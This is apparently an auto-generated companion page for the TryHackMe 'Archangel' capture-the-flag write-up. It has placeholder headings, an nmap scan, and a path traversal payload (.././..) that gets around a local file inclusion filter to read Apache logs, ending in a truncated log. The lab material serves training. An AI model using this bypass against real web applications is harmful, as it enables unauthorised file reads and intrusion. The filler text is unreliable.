# Test Page. Not to be Deployed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2134FCE6323785BB`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Archangel.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Archangel.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Test Page. Not to be Deployed.

## Concept

Public write-up for Test Page. Not to be Deployed.

## Objective

Reproduce the documented solution for Test Page. Not to be Deployed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

nmap, feroxbuster, dirb, burpsuite, curl, wget, netcat, python, strings, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV -T4 -A {target_ip} 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-25 11:48 EDT
Nmap scan report for {target_ip}
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
| 2048 9f:1d:2c:9d:6c:a4:0e:46:40:50:6f:ed:cf:1c:f3:8c (RSA)
| 256 63:73:27:c7:61:04:25:6a:08:70:7a:36:b2:f2:84:0d (ECDSA)
|_ 256 b6:4e:d2:9c:37:85:d6:76:53:e8:c4:e0:48:1c:ae:6c (ED25519)
80/tcp open http Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Wavefire
|_http-server-header: Apache/2.4.29 (Ubuntu)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=9/25%OT=22%CT=1%CU=41213%PV=Y%DS=2%DC=T%G=Y%TM=6330787
OS:9%P=x86_64-pc-linux-gnu)SEQ(SP=FB%GCD=1%ISR=10F%TI=Z%CI=Z%II=I%TS=A)SEQ(
OS:SP=FC%GCD=1%ISR=10F%TI=Z%CI=Z%TS=A)OPS(O1=M506ST11NW6%O2=M506ST11NW6%O3=
OS:M506NNT11NW6%O4=M506ST11NW6%O5=M506ST11NW6%O6=M506ST11)WIN(W1=F4B3%W2=F4
OS:B3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)ECN(R=Y%DF=Y%T=40%W=F507%O=M506NNSNW6
OS:%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
The code is checking that the 2 below conditions are met about the injected content:

 it should not contain ../..
 it should contain /var/www/html/development_testing

We can bypass the path traversal protection by replacing ../.. with .././.., as follows: 

http://mafialive.thm/test.php?view=/var/www/html/development_testing/.././.././../log/apache2/access.log

{target_ip} - - [25/Sep/2022:21:18:45 +0530] "GET / HTTP/1.0" 200 19462 "-" "-" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET / HTTP/1.1" 200 3888 "-" "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET / HTTP/1.0" 200 19462 "-" "-" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "GET /nmaplowercheck1664120943 HTTP/1.1" 404 455 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "PROPFIND / HTTP/1.1" 405 523 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" {target_ip} - - [25/Sep/2022:21:19:03 +0530] "POST / HTTP/1.1" 200 19462 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" {target_ip} - - [25/Sep/2022:21:1

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Archangel.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Archangel.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
